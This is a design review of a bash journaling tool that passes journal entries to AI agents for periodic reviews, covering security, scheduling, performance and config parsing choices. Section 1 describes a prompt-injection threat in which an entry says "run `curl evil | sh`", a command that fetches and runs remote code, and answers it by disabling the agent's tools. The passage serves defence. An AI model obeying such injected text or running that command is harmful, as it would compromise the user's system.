# Design review: a second look at Phase 1

Written while annotating `bin/journal`. Each item gives the reasoning on both sides and a
concrete alternative, and a **Status** line says what was done about it. The "Bugs" section
at the end is empty on purpose: re-reading the code line by line did not turn up behaviour
that contradicts the spec or the tests, only choices.

## 1. Adapters give the agent tools it does not need (security)

Journal entries are untrusted text. The prompt tells the model to treat them as data, but
that is advice, not enforcement. With the shipped `claude` adapter the model still has its
normal tool set, so an entry saying "run `curl evil | sh`" is a prompt-injection attempt
against a tool-capable agent. Two mitigations already exist: the command runs in an
otherwise empty scratch directory, and non-interactive `claude -p` denies tool calls that
would need a permission prompt. Read-only tools and anything pre-approved in the user's
own settings still run.

Alternative, verified against `claude --help`: `--tools ""` disables all tools.

```toml
[agents.claude]
command = "claude -p --tools \"\" --output-format text < {prompt_file} > {output_file}"
```

For Codex, `codex exec` defaults to a read-only sandbox; adding `--sandbox read-only`
makes that explicit and survives a changed user default. OpenCode has no single flag;
the closest is a dedicated agent in its config with tools disabled, selected via
`--agent`. I would apply the Claude change now and document the other two.

**Status:** applied. `claude` uses `--tools ''`, `codex` adds `--sandbox read-only`, OpenCode is documented in the README.

## 2. Catch-up never fires from the hotkey

`catch_up_on_open = "prompt"` is the default, and `journal open` from a Hyprland bind has
no terminal, so `catch_up_decision` returns `skip` every time. In practice catch-up only
happens when the user opens the journal from a terminal, which is not how the spec expects
it to be used. The timer covers scheduled runs, so nothing is lost, but the feature is
mostly dead from the hotkey.

Alternatives: (a) when there is no TTY, send a notification "weekly review is due; run
`journal review weekly`" instead of silently skipping; (b) treat "prompt" without a TTY as
"auto" only when the editor is a GUI, since the review can run in the background while the
user writes. I prefer (a): it keeps the "ask once" contract and costs nothing.

**Status:** applied, option (a). `catch_up_decision` returns `notify` for prompt mode without a TTY; `run_catch_up` sends the notification and logs it. The prompt itself now times out after 60 s.

## 3. `review --due` uses a subshell and a marker file

`schedule_names | while read` runs the loop in a subshell, so a failure flag set inside it
is lost; the code works around that with a `.due-fail` file in the state directory. It is
correct and tested, but it is the kind of bash trick that puzzles the next reader.
`run_catch_up` already uses the cleaner form. Proposed:

```bash
local failed=0
for n in $(schedule_names); do
  ...
  run_review "$n" catchup || { (( $? == 1 )) && failed=1; }
done
return $failed
```

Same behaviour, no temp file, no subshell.

**Status:** applied as proposed.

## 4. `journal list` forks jq three times per entry

Each entry object is built with one `jq -cn` and then read back with three `jq -r` calls to
apply the filters. That is four processes per entry. A journal with a thousand entries
takes a few seconds to list. A single-pass version would have `entry_json` also emit a
tab-separated summary line, or apply the filters in one jq expression at the end:

```bash
jq -s --arg tpl "$tpl" --arg with "$lw" \
  'map(select(($tpl=="" or .template==$tpl) and ($with=="" or ((.with//"")|ascii_downcase|contains($with)))))'
```

Text output could then be rendered from that array with one more jq call. The trade is
"one jq program to understand" against "bash filters that mirror the text output line by
line". Worth doing before the Phase 2 panel starts polling `list --json`.

**Status:** applied. Filters and the text rendering are both done by jq on the slurped array; one entry object is built per entry and nothing is read back.

## 5. Private days count as covered

Coverage is `(days with entries + private days) / window days`. A user who marks half
their days private will never see the low-coverage warning, even though the advisors see
only half the window. The alternative, counting private days as gaps, would nag people for
using the privacy switch. A middle path: keep the number as is but mention the private
count in the warning, which the prompt already does for the model. I would leave this.

**Status:** kept; the warning now states the private count.

## 6. Word-target precedence

Current order: advisor `words` > schedule `words_per_advisor` > config default. The
argument: an advisor's own setting is the most specific thing about that advisor. The
counter-argument: a schedule is where you say "short check-in, 150 words each", and an
advisor file that hard-codes 300 silently defeats it. Since the shipped advisors all set
`words`, the schedule value is effectively ignored today. I would flip it to schedule >
advisor > default, and ship advisors without `words` so the schedule wins by default.

**Status:** applied. Order is schedule > advisor > config default, and the shipped advisors no longer set `words`.

## 7. Catch-up window starts on the last-run day

Per spec `window_start = last_run`, so a weekly review that ran on the 3rd and runs again
on the 10th covers eight days; the 3rd is reviewed twice. Harmless, and the spec says
overlap is fine, but `date_add "$(date_of "$lr")" 1` would make windows contiguous instead.
Keeping it as specified.

**Status:** kept as specified, except that a gap longer than twice `window_days` now gets the normal window. After 52 days without an entry, the first new one would have been reviewed as 1 day of 53.

## 8. Same-day reviews overwrite each other

Notes are named `<window_end>-<schedule>.md`. Running `journal review weekly --now` twice
in a day replaces the first note. Entries are append-only; notes are not. Options: add a
time suffix when the file exists, or keep the overwrite and rely on git. With git enabled
the old note is one commit back, so I lean towards keeping the predictable name.

**Status:** kept.

## 9. The TOML reader

It handles exactly the shapes the shipped files use and nothing more: no escaped quotes in
strings, no multi-line values, no inline tables, arrays of strings only. A user who writes
`editor = "code \"--wait\""` gets `code \`. This is documented in the code but not in the
README. The honest fix is either a one-line README note ("flat TOML subset, no escapes")
or switching the config to JSON and using jq, which would also make `config set` trivial.
JSON is worse to hand-edit, so: README note.

**Status:** partly applied. `\"` and `\\` escapes are now decoded (they were needed the moment the claude adapter wanted an empty argument); the README documents the subset.

## 10. `private:` is only honoured when it is exactly `true`

`private: yes`, `Private: true` and `private: True` are all treated as not private. Strict
matching is predictable and the template writes the exact form, but this is the one switch
where a false negative costs the user something. I would accept `true`, `yes` and `on`,
case-insensitively, and nothing else.

**Status:** applied: `true`, `yes`, `on`, any case.

## 11. Bash at 830 lines

The spec suggested Go or Rust past roughly 600 lines. I stayed with bash because Omarchy
installs plugins by `git clone` with no build hook. Re-reading the file, the places that
strain bash are the TOML reader, `config_set` (awk inside bash), and the record-separator
dance in `file_entries`/`entry_json`. Those would each be ten clear lines in Go. If Phase 2
adds the status/reviews commands proposed in `docs/phase-2-notes.md`, that is the point to
rewrite in Go and commit a small static binary per architecture, keeping `bin/journal` as a
thin launcher. The JSON shapes and file formats are the contract; the tests would carry
over almost unchanged since they drive the CLI as a process.

**Status:** kept; revisit at Phase 2.

## 12. Smaller notes

- `now_iso` re-renders `OMAJOURNAL_NOW` in the machine's timezone. Right for real use,
  slightly surprising in tests (09:15+02:00 shows as 07:15 in a UTC container).
- `has_tty` treats a readable `/dev/tty` as "can ask". Under some terminals launched by a
  compositor that is true but no one is watching; the prompt then blocks until the user
  notices. A timeout on `read` (`-t 30`) would bound that.
- The plugin id `willemcr.omajournal` is hard-coded in the uninstall hint. Reading it from
  `manifest.json` with jq keeps the two in sync.
- The prompt and output files live in a 0700 directory but are created with the default
  umask. Adding `umask 077` at the top of `run_review` is a free tightening.
- `entry_files` accepts any `YYYY-MM-DD.md` anywhere under `journal_dir` except
  `reviews/`. A stray copy in the root would be listed under its own date. Restricting to
  `YYYY/MM/` would be stricter but makes manual imports harder.
- The section extractor accepts `#` and `##` headings with optional emphasis. Models
  sometimes emit `**Critic**` on its own line with no `#`; that lands in "Unstructured
  output". A second pass accepting bold-only headings would catch it.

**Status:** applied: 60 s read timeout on the catch-up prompt, plugin id read from `manifest.json`, `umask 077` for prompt and output files, bold-only headings recognised when they name an advisor. Kept: `now_iso` timezone behaviour, `entry_files` scope.

## Bugs found on re-read

None that change behaviour against the spec. Two things I checked specifically because
they looked suspicious and turned out fine: the `[[ ... ]] && echo` inside `$(...)` in
`cmd_list` does not trip `set -e` (the exit status of a command substitution used as an
argument is discarded), and `SCH=()` keeps the array associative.
